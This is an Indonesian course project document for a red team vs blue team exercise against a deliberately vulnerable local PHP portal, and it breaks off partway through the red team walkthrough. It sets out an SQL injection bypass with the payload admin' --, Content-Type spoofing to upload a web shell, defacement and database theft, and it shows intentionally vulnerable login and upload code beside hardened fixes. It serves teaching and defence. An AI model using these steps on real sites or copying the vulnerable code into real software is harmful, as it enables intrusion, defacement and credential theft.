# KPL Asesmen 3 — Kelompok Tim 2
## Dokumentasi Lengkap: Red Team 2 vs Blue Team 2

**Tema:** Unrestricted File Upload → Web Shell → Defacing → Data Breach

---


---

# KPL Asesmen 3 — Kelompok Tim 2 (Red Team 2 vs Blue Team 2)

Proyek simulasi serangan dan pertahanan aplikasi web dengan tema **Unrestricted File Upload → Web Shell → Defacing → Data Breach**. Kedua target dibangun dengan **PHP + SQLite** — realistis seperti website beneran, web shell bisa dieksekusi langsung.

- **Video Simulasi (YouTube):** `[Link YouTube]`
- **Dokumentasi:**
  - [Skema Proyek KPL](docs/Skema_Proyek_KPL_Asesmen3_Tim2.pdf)
  - [Modul Teknis KPL](docs/Modul_Teknis_KPL_Tim2.pdf)
  - [🔵 Panduan Blue Team](blue-team/PANDUAN_BLUE_TEAM.md)
  - [🔴 Panduan Red Team](red-team/PANDUAN_RED_TEAM.md)

---

## 🏗️ Struktur Folder

```text
asesmen3-kpl-tim2/
├── README.md
├── requirements.txt
├── .gitignore
├── docs/
│
├── blue-team/                 # 🔵 BLUE TEAM — Defender & Builder
│   ├── v1-vulnerable/         # Target RENTAN (PHP)
│   ├── v2-hardened/           # Target AMAN + SOC (PHP)
│   ├── run_v1.sh              # Jalankan v1
│   ├── run_v2.sh              # Jalankan v2
│   └── reset_v1.sh            # Reset v1 setelah deface
│
└── red-team/                  # 🔴 RED TEAM — Attacker Arsenal
    ├── deface_page.html       # Deface EPIC (Ali)
    ├── webshell.php           # Mini Web Shell (Kelvin)
    ├── c99.php                # Full C99 Shell (Kelvin)
    ├── sqli_login.py          # Tool #1: SQLi Bypass (Arsa → Kelvin)
    ├── upload_webshell.py     # Tool #2: Upload Webshell (Arsa)
    ├── deface.py              # Tool #3: Deface Executor (Ali)
    ├── db_exfil.py            # Tool #4: DB Exfiltration (Lutfi)
    ├── test_normal_upload.py  # Tool #5: Verifikasi v2 (Andi)
    ├── BURPSUITE_GUIDE.md     # Panduan Burp Suite (Adit)
    └── POC_REPORT.md          # Laporan Lengkap (Lutfi)
```

---

## 🔴 Red Team 2 — 6 Orang, 6 Senjata!

| No | Nama | Peran | Senjata | Aksi Serangan |
|:---:|:---|:---|:---|:---|
| 1 | **Adit** | Recon Specialist | 🔍 **Burp Suite** | Petakan endpoint, intercept traffic, inspeksi form, identifikasi celah validasi |
| 2 | **Kelvin** | Exploit & Bypass | 🔓 `sqli_login.py` | SQL Injection bypass → dapatkan session admin → `cookie.txt` |
| 3 | **Arsa** | Toolsmith & Deployer | 🐚 `upload_webshell.py` | Bangun 4 tools + jalankan upload webshell ke server! |
| 4 | **Ali** | Team Lead & Defacing | 🔥 **Manual via Browser** | Buka webshell → edit `index.php` → paste deface → **BOOM!** |
| 5 | **Lutfi** | Post-Exploitation | 🗄️ `db_exfil.py` | Curi `portal.db` → bongkar kredensial → **DATA BREACH!** |
| 6 | **Andi** | Re-Test & Verify | 🛡️ `test_normal_upload.py` | Ulangi serangan ke v2 → buktikan semua ditolak & tercatat |

---

## 🔴 Alur Serangan Step-by-Step

```
┌─────────────────────────────────────────────────────────────────┐
│  ① RECON — Adit (Burp Suite)                                    │
│  Proxy browser ke Burp → Target Scope → Site map                │
│  Intercept traffic → analisis form upload → identifikasi celah  │
│  Tools: Burp Suite Community + Browser                          │
├─────────────────────────────────────────────────────────────────┤
│  ② SQLi BYPASS — Kelvin                                         │
│  cd red-team && python3 sqli_login.py http://127.0.0.1:8000    │
│  Hasil: PHPSESSID admin → cookie.txt                            │
├─────────────────────────────────────────────────────────────────┤
│  ③ UPLOAD WEBSHELL — Arsa                                       │
│  python3 upload_webshell.py http://127.0.0.1:8000               │
│  Content-Type spoofed: image/jpeg → lolos!                      │
│  Hasil: webshell.php live → webshell_url.txt                    │
├─────────────────────────────────────────────────────────────────┤
│  ④ DEFACE — Ali AMBIL ALIH! 🔥💀                                │
│  Buka browser → akses URL di webshell_url.txt                   │
│  File Manager → klik index.php → Edit → PASTE deface_page.html  │
│  SAVE → buka homepage → "HACKED BY RED TEAM 2" 🔥              │
├─────────────────────────────────────────────────────────────────┤
│  ⑤ DATA EXFILTRATION — Lutfi 🗄️                                │
│  python3 db_exfil.py http://127.0.0.1:8000                      │
│  Download portal.db → bongkar username & password!              │
│  Hasil: stolen_portal.db + stolen_credentials.txt               │
├─────────────────────────────────────────────────────────────────┤
│  ⑥ RE-TEST v2 — Andi                                            │
│  python3 test_normal_upload.py http://127.0.0.1:8000            │
│  Upload PNG valid → HARUS BERHASIL                              │
│  Buka /soc.php → semua serangan tercatat!                       │
└─────────────────────────────────────────────────────────────────┘
```

---

## Perbandingan v1 vs v2

| Aspek | `v1-vulnerable` — RENTAN | `v2-hardened` — AMAN |
|:---|:---|:---|
| **Query Login** | String interpolation → SQLi | Parameterized query + SQLi detection |
| **Validasi Upload** | Hanya cek `Content-Type` header | Whitelist ekstensi + magic bytes |
| **Nama File** | Nama asli → path traversal | `basename()` + UUID rename |
| **Folder Upload** | `uploads/` → PHP executable | `safe_uploads/` → terisolasi |
| **Monitoring** | Tidak ada | SOC Dashboard + `security.log` + Discord |
| **Integritas** | Tidak ada | SHA-256 file integrity check |

---

## Cara Menjalankan

### 1. Target v1 (Rentan)
```bash
cd blue-team
./run_v1.sh           # http://0.0.0.0:8000
./reset_v1.sh         # Reset setelah demo
```

### 2. Target v2 (Aman + SOC)
```bash
cd blue-team
./run_v2.sh           # http://0.0.0.0:8000
# SOC: http://127.0.0.1:8000/soc.php
```

### 3. Tunnel Publik (Alya)
```bash
cloudflared tunnel --url http://localhost:8000
```

### 4. Serangan Red Team — STEP BY STEP
```bash
cd red-team

# Adit: Recon via Burp Suite (lihat BURPSUITE_GUIDE.md)
# Kelvin: SQLi bypass
python3 sqli_login.py http://127.0.0.1:8000

# Arsa: Upload webshell
python3 upload_webshell.py http://127.0.0.1:8000

# Ali: Deface manual (buka browser → webshell → edit index.php)
# Atau via terminal:
python3 deface.py http://127.0.0.1:8000

# Lutfi: Curi database
python3 db_exfil.py http://127.0.0.1:8000

# Andi: Verifikasi v2
python3 test_normal_upload.py http://127.0.0.1:8000
```

---

## 📋 Checklist Pengumpulan
- [x] Repository dengan struktur `blue-team/` + `red-team/`
- [x] Target v1 (PHP rentan) + v2 (PHP hardened + SOC)
- [x] 5 tools Red Team (`sqli_login`, `upload_webshell`, `deface`, `db_exfil`, `test_normal_upload`)
- [x] Payload: `webshell.php` + `c99.php`
- [x] Deface page EPIC (`deface_page.html`)
- [x] Panduan Burp Suite (`BURPSUITE_GUIDE.md`)
- [x] Laporan PoC (`POC_REPORT.md`)
- [ ] Video YouTube

---

# 🎯 SKEMA LENGKAP — Red Team 2 vs Blue Team 2

> **KPL Asesmen 3 — Kelompok Tim 2**
> **Tema:** Unrestricted File Upload → Web Shell → Defacing → Data Breach
>
> ✅ Semua kontrol keamanan sudah dipasang. Semua tool sudah di-test. Semua panduan sudah lengkap.

---

## 📁 STRUKTUR PROYEK

```
asesmen3-kpl-tim2/
│
├── README.md                        ← Landing page proyek
├── requirements.txt                 ← Python deps (requests)
├── .gitignore
│
├── docs/
│   ├── Skema_Proyek_KPL_Asesmen3_Tim2.pdf
│   └── Modul_Teknis_KPL_Tim2.pdf
│
├── 🔵 blue-team/
│   ├── PANDUAN_BLUE_TEAM.md         ← Panduan lengkap Blue Team
│   │
│   ├── v1-vulnerable/               ← Target RENTAN
│   │   ├── index.php, login.php, upload.php, dashboard.php
│   │   ├── api_posts.php, config.php, logout.php
│   │   ├── portal.db, index.default.php
│   │   └── uploads/
│   │
│   ├── v2-hardened/                 ← Target AMAN + SOC
│   │   ├── index.php, login.php, upload.php, dashboard.php
│   │   ├── api_posts.php, config.php, soc.php
│   │   ├── logout.php, portal.db
│   │   ├── safe_uploads/, security.log
│   │   └── (SOC Dashboard tersembunyi di /soc.php)
│   │
│   ├── run_v1.sh                    ← Jalankan v1 (rentan)
│   ├── run_v2.sh                    ← Jalankan v2 (aman)
│   └── reset_v1.sh                  ← Reset v1 setelah deface
│
└── 🔴 red-team/
    ├── PANDUAN_RED_TEAM.md          ← Panduan lengkap Red Team
    ├── BURPSUITE_GUIDE.md           ← Panduan Burp Suite (Adit)
    ├── POC_REPORT.md                ← Laporan celah keamanan
    │
    ├── 🛠️ Tools:
    ├── sqli_login.py                ← Tool #1: SQLi Bypass (Kelvin)
    ├── upload_webshell.py           ← Tool #2: Upload Webshell (Arsa)
    ├── deface.py                    ← Tool #3: Deface (Ali)
    ├── db_exfil.py                  ← Tool #4: Data Exfiltration (Lutfi)
    ├── test_normal_upload.py        ← Tool #5: Re-test v2 (Andi)
    │
    ├── 🐚 Payload:
    ├── shell.php                    ← Custom shell (⭐ DEFAULT)
    ├── c99.php                      ← C99 full shell
    ├── webshell.php                 ← Mini shell
    │
    └── 🎨 Deface:
        └── deface_page.html         ← EPIC deface (Ali)
```

---

## 👥 PERAN LENGKAP

### 🔵 BLUE TEAM 2 (6 orang)

| No | Nama | Peran | Tanggung Jawab |
|:--:|------|-------|----------------|
| 1 | **Zevldo** | Lead App Developer | Struktur aplikasi, halaman utama, kerapian repo |
| 2 | **Fasya** | Backend Dev (v1) | Login & upload yang sengaja RENTAN |
| 3 | **Moses** | Security Engineer (v2) | Menambal 11 celah keamanan |
| 4 | **Alma** | SOC / Monitoring | Logging, alert, integrity check |
| 5 | **Alya** | Host & Tunneling | Jalankan server, cloudflared |
| 6 | **Lala** | Docs & Video | README.md, rekam layar, penjelasan v1 vs v2 |

### 🔴 RED TEAM 2 (6 orang)

| No | Nama | Peran | Aksi Serangan | Tools |
|:--:|------|-------|---------------|-------|
| 1 | **Adit** | Recon Specialist | Petakan target, inspeksi form, identifikasi celah | Burp Suite |
| 2 | **Kelvin** | Exploit & Bypass | SQLi bypass → dapetin session admin | `sqli_login.py` |
| 3 | **Arsa** | Toolsmith & Deployer | Bangun tools + upload webshell ke server | `upload_webshell.py` |
| 4 | **Ali** | Defacing Specialist | Buka webshell → upload deface → overwrite index.php | Browser manual |
| 5 | **Lutfi** | Post-Exploitation | Curi database → bongkar kredensial | `db_exfil.py` |
| 6 | **Andi** | Re-Test & Verify | Uji v2 — buktikan semua gagal & tercatat | `test_normal_upload.py` |

---

## 🔴 ALUR SERANGAN RED TEAM

```
┌───────────────────────────────────────────────────────────────┐
│                                                               │
│  ① ADIT — RECON (Burp Suite)                                  │
│      → Proxy browser ke Burp (127.0.0.1:8080)                │
│      → Intercept traffic → mapping endpoint                   │
│      → Identifikasi: upload.php cuma cek Content-Type         │
│                                                               │
│  ② KELVIN — SQLi BYPASS                                       │
│      → Intercept POST /login.php di Burp                     │
│      → Ubah: username=admin' --                              │
│      → Forward → 302 Redirect ke dashboard                   │
│      → Hasil: Session admin didapat                          │
│      ATAU: python3 sqli_login.py http://127.0.0.1:8000       │
│      → cookie.txt                                             │
│                                                               │
│  ③ ARSA — UPLOAD WEBSHELL                                     │
│      → Intercept POST /upload.php di Burp                    │
│      → Spoof Content-Type: application/x-php → image/jpeg    │
│      → Forward → shell.php terupload                         │
│      ATAU: python3 upload_webshell.py http://127.0.0.1:8000  │
│      → webshell_url.txt                                       │
│                                                               │
│  ④ ALI — DEFACE 🔥💀                                          │
│      → Buka /uploads/shell.php                               │
│      → Panel "💀 DEFACE" (merah)                              │
│      → Pilih deface_page.html → target ../index.php          │
│      → Klik "OVERWRITE SEKARANG"                              │
│      → Buka homepage → "HACKED BY RED TEAM 2"               │
│                                                               │
│  ⑤ LUTFI — DATA EXFILTRATION 🗄️                              │
│      → python3 db_exfil.py http://127.0.0.1:8000             │
│      → Download portal.db → bongkar kredensial               │
│      → Hasil: stolen_portal.db + stolen_credentials.txt       │
│                                                               │
│  ⑥ ANDI — RE-TEST v2                                         │
│      → Alya switch ke v2: ./run_v2.sh                        │
│      → python3 test_normal_upload.py (PNG harus BERHASIL)    │
│      → Semua serangan lain ke v2 → DITOLAK + TERCATAT        │
│                                                               │
└───────────────────────────────────────────────────────────────┘
```

---

## 🛡️ 11 KONTROL KEAMANAN v2 (Moses)

| # | Kontrol | v1 (RENTAN) | v2 (AMAN) | Tipe
|:--:|---------|-------------|-----------|------|
| 1 | Query Login | String interpolation | Parameterized query | SQLi |
| 2 | SQLi Detection | Tidak ada | Regex + logging | SQLi |
| 3 | Validasi Upload | Content-Type (client) | Whitelist ekstensi | Upload |
| 4 | Magic Bytes | Tidak ada | Cek PNG/JPEG header | Upload |
| 5 | Path Traversal | Nama asli spoofable | `basename()` | Upload |
| 6 | Overwrite File | Nama asli tidak berubah | UUID random rename | Upload |
| 7 | Password Hash | PLAINTEXT ❌ | `password_hash(bcrypt)` | Auth |
| 8 | CSRF Token | Tidak ada | Generated per-session | Auth |
| 9 | Rate Limiting | Tidak ada | 5x gagal → lock 15 menit | Auth |
| 10 | Session Cookie | Default | HttpOnly + SameSite + Strict | Session |
| 11 | Security Headers | Tidak ada | CSP + X-Frame + NoSniff | Header |

### Layering Pertahanan (Defense in Depth):
```
Layer 1: Network     → Security Headers (CSP, X-Frame-Options)
Layer 2: Session     → Cookie hardening + CSRF token
Layer 3: Auth        → Parameterized query + bcrypt + rate limit
Layer 4: Upload      → Whitelist + magic bytes + basename + UUID
Layer 5: Monitoring  → SOC dashboard + security.log + Discord webhook
Layer 6: Integrity   → SHA-256 file hash + integrity violation alert
```

---

## 📊 SOC MONITORING (Alma)

### Dashboard
```
██╗    ██╗ █████╗ ██████╗ ███╗   ██╗██╗███╗   ██╗ ██████╗
██║    ██║██╔══██╗██╔══██╗████╗  ██║██║████╗  ██║██╔════╝
██║ █╗ ██║███████║██████╔╝██╔██╗ ██║██║██╔██╗ ██║██║  ███╗
██║███╗██║██╔══██║██╔══██╗██║╚██╗██║██║██║╚██╗██║██║   ██║
╚███╔███╔╝██║  ██║██║  ██║██║ ╚████║██║██║ ╚████║╚██████╔╝
 ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝╚═╝╚═╝  ╚═══╝ ╚═════╝

SOC Monitor — Portal Informasi Akademik v2-hardened
══════════════════════════════════════════════════
  Host: Linux ...
  PID:  12345
  Time: 2026-12-25 15:00:00
══════════════════════════════════════════════════

▶ Total Alerts       : 3
▶ SQLi Attempts      : 1
▶ Blocked Uploads    : 1
▶ Failed Logins      : 1
▶ Rate Limits        : 0
▶ Integrity Violation: 0

▶ index.php Integrity: [✔] INTACT
▶ Baseline SHA-256   : a0d4793a80aa17f9...

──────────────────────────────────────────────────
[2026-12-25 15:31:05] ALERT=SQLI_ATTEMPT IP=127.0.0.1 DETAIL=username=admin' --
[2026-12-25 15:31:05] ALERT=LOGIN_FAILED IP=127.0.0.1 DETAIL=username=admin' --
[2026-12-25 15:31:11] ALERT=BLOCKED_UPLOAD IP=127.0.0.1 DETAIL=bad_extension:shell.php
──────────────────────────────────────────────────
[auto-refresh 3s]
```

### Akses SOC Monitor
```
http://127.0.0.1:8000/soc.php
```

---

## 🎬 RUNDOWN VIDEO (8-12 Menit)

| Scene | Durasi | Konten | Pemain |
|-------|--------|--------|--------|
| **1. Intro** | 1 min | Perkenalan Tim 2, tema serangan, skema localhost + tunnel | Semua |
| **2. Kondisi Awal** | 1 min | Alya tampilkan v1 normal + nyalakan cloudflared | Alya, Lala |
| **3. Red Team Attack** | 3-4 min | Adit recon → Kelvin bypass → Arsa upload → **Ali DEFACE** → Lutfi curi data | Red Team |
| **4. Blue Team Hardening** | 3 min | Lala jelaskan v1 vs v2, Moses tunjukkan 11 kontrol, Alma demo SOC | Blue Team |
| **5. Final Battle** | 2 min | Split screen: Andi serang v2 (gagal) + Alma tampilkan alert SOC | Andi, Alma |
| **6. Outro** | 30 sec | Kesimpulan, penutup | Semua |

---

## 🚀 CARA MENJALANKAN

### Setup Blue Team (Alya)
```bash
# Terminal 1 — v1 (rentan, target serangan)
cd blue-team && ./run_v1.sh     # http://127.0.0.1:8000

# Terminal 2 — Tunnel publik (opsional)
cloudflared tunnel --url http://localhost:8000

# Reset setelah demo
cd blue-team && ./reset_v1.sh

# Switch ke v2 (untuk re-test)
cd blue-team && ./run_v2.sh     # http://127.0.0.1:8000
# SOC Monitor: ./soc_monitor.sh (terminal LIVE)
```

### Attack Red Team (Step-by-step)
```bash
cd red-team

# Adit: Burp Suite → manual recon
# Kelvin: bypass login
python3 sqli_login.py http://127.0.0.1:8000

# Arsa: upload webshell
python3 upload_webshell.py http://127.0.0.1:8000

# Ali: buka browser → /uploads/shell.php → upload deface → overwrite index.php

# Lutfi: curi database
python3 db_exfil.py http://127.0.0.1:8000

# Andi: re-test v2
python3 test_normal_upload.py http://127.0.0.1:8000
```

### Attack Red Team (Manual — Burp Suite)
```
1. Setup Burp proxy browser ke 127.0.0.1:8080
2. Intercept POST /login.php → ubah username=admin' --
3. Forward → masuk dashboard
4. Intercept POST /upload.php → spoof Content-Type jadi image/jpeg
5. Forward → webshell terupload
6. Browser → /uploads/shell.php → deface panel → upload deface_page.html
```

---

## ✅ CHECKLIST PENGUMPULAN AKHIR

- [x] Repository: struktur `blue-team/` + `red-team/` rapi
- [x] v1-vulnerable: target PHP rentan
- [x] v2-hardened: 11 kontrol keamanan + SOC + bcrypt + CSRF + rate limiter
- [x] SOC Dashboard: terminal-style, real-time, tersembunyi
- [x] Red Team Tools: 5 Python script (1 per pemain)
- [x] Web Shell: `shell.php` (custom, dark theme, upload+overwrite)
- [x] Deface Page: EPIC — matrix rain + glitch + skull ASCII
- [x] Panduan Blue Team: peran, penjelasan kontrol, cara run, rundown
- [x] Panduan Red Team: manual Burp Suite + tools otomatis
- [x] Panduan Burp Suite: setup proxy → intercept → spoof → forward
- [x] PoC Report: kerentanan, langkah reproduksi, dampak, re-test
- [ ] Video YouTube (upload & link di README)

---

# 🔵 PANDUAN LENGKAP BLUE TEAM 2 — Defender & Builder

> **Tema:** Pertahanan terhadap Unrestricted File Upload → Web Shell → Defacing
> **Target:** `blue-team/v1-vulnerable` (rentan) vs `blue-team/v2-hardened` (aman)
> **Tujuan:** Membangun aplikasi rentan (v1), menambalnya (v2), memantau serangan (SOC), dan membuktikan pertahanan berhasil.

---

## 👥 Peran & Tanggung Jawab

| # | Nama | Peran | Tanggung Jawab |
|---|------|-------|----------------|
| 1 | **Zevldo** | Lead App Developer | Merancang struktur aplikasi (v1 & v2), halaman utama (index), jaga kerapian repo |
| 2 | **Fasya** | Backend Dev (v1) | Bangun backend login & upload yang **sengaja rentan** |
| 3 | **Moses** | Security Engineer (v2) | Menambal semua celah: parameterized query, whitelist, magic bytes, UUID |
| 4 | **Alma** | SOC / Monitoring | Logging serangan, Discord webhook, file integrity check, dashboard `/soc` |
| 5 | **Alya** | Host & Tunneling | Jalankan server, nyalakan cloudflared, switch v1 → v2 |
| 6 | **Lala** | Docs & Video | README, perbandingan v1 vs v2, rekam layar Blue Team |

---

## 🏗️ Arsitektur Aplikasi

```
blue-team/
├── v1-vulnerable/        # Target RENTAN (dibuat sengaja ada celah)
│   ├── index.php         # Halaman utama
│   ├── login.php         # Login — SQL Injection
│   ├── upload.php        # Upload — File Upload vuln
│   ├── dashboard.php     # Panel admin
│   ├── api_posts.php     # JSON API
│   ├── config.php        # Config + database
│   └── uploads/          # Folder upload (PHP executable!)
│
├── v2-hardened/          # Target AMAN + SOC
│   ├── index.php         # Halaman utama + integrity check
│   ├── login.php         # Login — parameterized query
│   ├── upload.php        # Upload — whitelist + magic bytes + UUID
│   ├── dashboard.php     # Panel admin
│   ├── api_posts.php     # JSON API
│   ├── soc.php           # SOC Dashboard (monitoring!)
│   ├── config.php        # Config + logging + Discord webhook
│   ├── safe_uploads/     # Upload aman (UUID rename)
│   └── security.log      # Log serangan
│
├── run_v1.sh             # Jalankan v1 (rentan)
├── run_v2.sh             # Jalankan v2 (aman)
└── reset_v1.sh           # Reset v1 setelah deface
```

---

## 📋 Cara Menjalankan

### v1-vulnerable (rentan)
```bash
cd blue-team
./run_v1.sh              # http://127.0.0.1:8000
```

### v2-hardened (aman)
```bash
cd blue-team
./run_v2.sh              # http://127.0.0.1:8000

# di terminal TERPISAH (Alma/SOC lead):
./soc_monitor.sh         # Live monitoring terminal!
```

### Reset v1 setelah demo (Alya)
```bash
cd blue-team
./reset_v1.sh            # Kembalikan index.php + bersihkan uploads/
```

---

## 🛡️ 5 KONTROL KEAMANAN v2 (Penjelasan Detail)

Ini inti pertahanan Blue Team. Moses menambal celah dari v1 satu per satu.

---

### Kontrol #1 — Parameterized Query (Cegah SQL Injection)

**❌ v1 (RENTAN)** — string interpolation:
```php
// login.php (v1)
$query = "SELECT * FROM users WHERE username = '$username' AND password = '$password'";
$user = $db->query($query)->fetch();
```
> Payload `admin' --` bisa nutup string SQL & bypass password.

**✅ v2 (AMAN)** — prepared statement:
```php
// login.php (v2)
$stmt = $db->prepare(
    "SELECT id, username, role, full_name FROM users
     WHERE username = :username AND password = :password"
);
$stmt->execute(['username' => $username, 'password' => $password]);
$user = $stmt->fetch();
```
> Input dipisah dari query — SQL injection mustahil.

**Bonus:** v2 juga deteksi pola SQLi sebelum query:
```php
if (preg_match(SQLI_PATTERN, $username) || preg_match(SQLI_PATTERN, $password)) {
    log_security_event('SQLI_ATTEMPT', "username={$username}");
}
```

---

### Kontrol #2 — Whitelist Ekstensi (Cegah Upload PHP)

**❌ v1** — cuma cek Content-Type dari client (bisa spoof):
```php
if ($f['type'] !== 'image/jpeg' && $f['type'] !== 'image/png') {
    // tolak — TAPI Content-Type bisa diubah attacker!
}
```

**✅ v2** — validasi ekstensi di server:
```php
$ext = strtolower(pathinfo($cleanName, PATHINFO_EXTENSION));
if (!in_array($ext, ['jpg', 'jpeg', 'png'])) {
    log_security_event('BLOCKED_UPLOAD', "bad_extension:{$origName}");
    http_response_code(403);
    exit;
}
```

---

### Kontrol #3 — Magic Bytes Validation (Cegah File Palsu)

**❌ v1** — gak cek isi file, cuma header HTTP.

**✅ v2** — baca isi beneran:
```php
function is_valid_image_magic_bytes($filepath): bool {
    $header = file_get_contents($filepath, false, null, 0, 8);
    // PNG: \x89 P N G \r\n\x1a\n
    // JPEG: \xff\xd8\xff
    return str_starts_with($header, "\x89PNG\r\n\x1a\n")
        || str_starts_with($header, "\xff\xd8\xff");
}
```
> Walau file di-rename `.jpg`, kalau isinya PHP → tetap ditolak.

---

### Kontrol #4 — UUID Rename + basename (Cegah Path Traversal)

**❌ v1** — pakai nama asli → `../index.php` bisa overwrite:
```php
$target = UPLOAD_DIR . '/' . $f['name'];   // "..\\..\\index.php" lolos!
```

**✅ v2** — sanitasi + rename acak:
```php
$cleanName = basename($origName);           // buang path traversal
$safeName  = bin2hex(random_bytes(16)) . '.' . $ext;  // UUID acak
move_uploaded_file($tmpPath, UPLOAD_DIR . '/' . $safeName);
```
> File jadi `92bb6539f1a4d2e7...png` — attacker gak bisa tebak/overwrite.

---

### Kontrol #5 — Logging & Alerting (SOC Monitoring)

Setiap serangan dicatat oleh Alma:
```php
function log_security_event($event_type, $detail): void {
    $msg = "[{$ts}] ALERT={$event_type} IP={$ip} DETAIL={$detail}";
    file_put_contents('security.log', $msg, FILE_APPEND);   // log file
    if (DISCORD_WEBHOOK) {
        // kirim ke Discord real-time
    }
}
```

**File integrity check** (SHA-256):
```php
define('INDEX_BASELINE_HASH', hash_file('sha256', 'index.php'));
// Setiap index.php diakses, cek hash-nya
if (get_file_hash(INDEX_PATH) !== INDEX_BASELINE_HASH) {
    log_security_event('INTEGRITY_VIOLATION', 'index.php modified!');
}
```

---

## 📊 SOC Live Terminal (`soc_monitor.sh`)

**SOC Lead** jalankan di terminal terpisah:
```bash
cd blue-team
./soc_monitor.sh
```
Setiap serangan Red Team → langsung muncul di terminal ini **WARNING** dengan warna (merah = alert, kuning = warning).

Security log juga tersedia di web: `http://127.0.0.1:8000/soc.php`

```
┌─────────────────────────────────────────┐
│  Statistik serangan:                    │
│  • Total Alerts                         │
│  • SQLi Attempts                        │
│  • Blocked Uploads                      │
│  • Failed Logins                        │
│  • Integrity Violations                 │
├─────────────────────────────────────────┤
│  File Integrity: ✅ INTACT / 🚨 MODIFIED│
├─────────────────────────────────────────┤
│  Security Log (100 terakhir):           │
│  [timestamp] ALERT=SQLI_ATTEMPT ...     │
│  [timestamp] ALERT=BLOCKED_UPLOAD ...   │
└─────────────────────────────────────────┘
```

Auto-refresh setiap 5 detik.

---

## 🔔 Setup Discord Webhook (Alma)

1. Discord → Server → Channel → **Edit** → **Integrations** → **Webhooks**
2. Klik **New Webhook** → copy URL
3. Set sebelum run:
```bash
export DISCORD_WEBHOOK_URL="https://discord.com/api/webhooks/..."
cd blue-team
./run_v2.sh
```

---

## 📈 Perbandingan Serangan: v1 vs v2

| Serangan Red Team | v1 (RENTAN) | v2 (AMAN) |
|-------------------|:-----------:|:---------:|
| SQLi Login Bypass | ✅ Berhasil (302) | ❌ Ditolak (200) + log |
| Upload Web Shell | ✅ Berhasil (200) | ❌ Ditolak (403) |
| Upload PNG valid | ✅ Berhasil | ✅ Berhasil (UUID) |
| Deface index.php | ✅ Berhasil | ❌ Ditolak |
| Data Exfiltration | ✅ Berhasil | ❌ Terblokir |
| Deteksi serangan | ❌ Tidak ada | ✅ Tercatat SOC |

---

## 🔬 Celah yang MASIH BISA DIPERBAIKI (Battle Plan)

Kalau mau nilai maksimal, Blue Team bisa nambah:

| Prioritas | Perbaikan | Cara |
|-----------|-----------|------|
| 🔴 KRITIS | Password hash | `password_hash($pw, PASSWORD_BCRYPT)` |
| 🟠 TINGGI | CSRF token | Generate token per session, cek di form |
| 🟠 TINGGI | Rate limiting | Lockout setelah 5x gagal login |
| 🟡 MENENGAH | Cookie hardening | `session_set_cookie_params(httponly, samesite, secure)` |
| 🟡 MENENGAH | Security headers | CSP, X-Frame-Options, X-Content-Type-Options |
| 🔵 RENDAH | File permission | `chmod 444 index.php` |

---

## 🎬 Alur Demo Blue Team (Rundown Video)

### Scene: Blue Team Hardening (3 menit)
1. **Lala** — jelasin struktur kode v1 vs v2
2. **Moses** — tunjukin SQLi fix (string interpolation → parameterized query)
3. **Moses** — tunjukin upload fix (whitelist + magic bytes + UUID)
4. **Alma** — demo SOC dashboard + log serangan masuk
5. **Zevldo** — rapikan repo & presentasi struktur

### Scene: Final Battle (2 menit)
- Split screen: Andi (Red) kirim serangan → Alma (Blue) tampilin alert di SOC

---

## ✅ Checklist Blue Team

- [x] v1-vulnerable jalan (rentan, buat demo serangan)
- [x] v2-hardened jalan (aman + SOC)
- [x] 5 kontrol keamanan terpasang
- [x] SOC dashboard monitoring real-time
- [x] Discord webhook alert
- [x] File integrity check (SHA-256)
- [x] Logging serangan ke `security.log`
- [ ] (Opsional) Tambah password hash + CSRF + rate limiting
---

# 🔴 PANDUAN LENGKAP RED TEAM 2 — Manual & Tools

> **Tema:** Unrestricted File Upload → Web Shell → Defacing → Data Breach
> **Target:** `blue-team/v1-vulnerable` (PHP rentan)
> **Tujuan:** Buktikan celah keamanan bisa dieksploitasi, lalu tunjukkan v2 memblokir semuanya.

---

## 👥 Peran & Alur Serangan

| # | Nama | Peran | Aksi |
|---|------|-------|------|
| 1 | **Adit** | Recon | Petakan target pakai Burp Suite (intercept & site map) |
| 2 | **Kelvin** | SQLi Bypass | Injeksi SQL → session admin |
| 3 | **Arsa** | Upload Webshell | Deploy `shell.php` dengan Content-Type spoofing |
| 4 | **Ali** | Deface | Upload deface → overwrite `index.php` |
| 5 | **Lutfi** | Data Exfil | Curi `portal.db` → bongkar kredensial |
| 6 | **Andi** | Re-Test v2 | Buktikan semua serangan gagal di v2 |

---

## 🛠️ Persiapan (Semua)

### Tools yang dibutuhkan
- **Browser** (Chrome/Firefox)
- **Burp Suite Community** — buat Adit & Kelvin
- **Python 3** — buat tools Arsa
- **Terminal**

### Jalankan target v1
```bash
cd blue-team
./run_v1.sh          # http://127.0.0.1:8000
```

---

# 📖 BAGIAN MANUAL (Tanpa Tools Otomatis)

Cara ini **full manual** — pakai browser + Burp Suite. Cocok buat dipelajari & direkam video.

---

## 🔍 FASE 1 — RECON (Adit)

### 1.1 Setup Burp Suite Proxy
1. Buka **Burp Suite** → tab **Proxy** → **Intercept** → pastikan `Intercept is on`
2. Set proxy browser ke `127.0.0.1:8080`
3. Browser buka target → semua request lewat Burp

### 1.2 Mapping Endpoint
1. Buka `http://127.0.0.1:8000/` → halaman utama
2. Buka `http://127.0.0.1:8000/login.php` → halaman login
3. Login normal dulu buat lihat dashboard:
   - Username: `admin`
   - Password: `AdminKampus#2026`
4. Buka `http://127.0.0.1:8000/dashboard.php` → ada form "Unggah Media"

### 1.3 Temuan Recon
Buka **Burp → Target → Site map**, lo bakal lihat:
```
/
├── index.php          (halaman utama)
├── login.php          (login — target SQLi)
├── dashboard.php      (panel admin)
├── upload.php         (upload — target file upload)
├── api_posts.php      (JSON API)
├── logout.php
└── uploads/           (folder upload — bisa diakses!)
```

**Inspeksi form upload** (DevTools → Elements):
```html
<input type="file" accept=".jpg,.jpeg,.png" />
```
> `accept` cuma validasi **di browser** — bisa di-bypass dengan Burp!

**Kesimpulan Adit:**
- ✅ Endpoint upload: `POST /upload.php`
- ✅ Validasi cuma `Content-Type` header (client-side spoofable)
- ✅ File disimpan di `uploads/` dengan **nama asli** (PHP bisa dieksekusi)

---

## 💉 FASE 2 — SQLi BYPASS (Kelvin)

### 2.1 Intercept request login
1. Burp → **Intercept ON**
2. Buka `login.php`, isi bebas (contoh: `test` / `test`)
3. Klik Masuk → Burp nangkep:

```http
POST /login.php HTTP/1.1
Host: 127.0.0.1:8000
Content-Type: application/x-www-form-urlencoded

username=test&password=test
```

### 2.2 Modify payload
Ubah body jadi:
```http
username=admin' --&password=x
```
> `admin'` nutup string SQL, `--` bikin sisa query jadi komentar

### 2.3 Forward
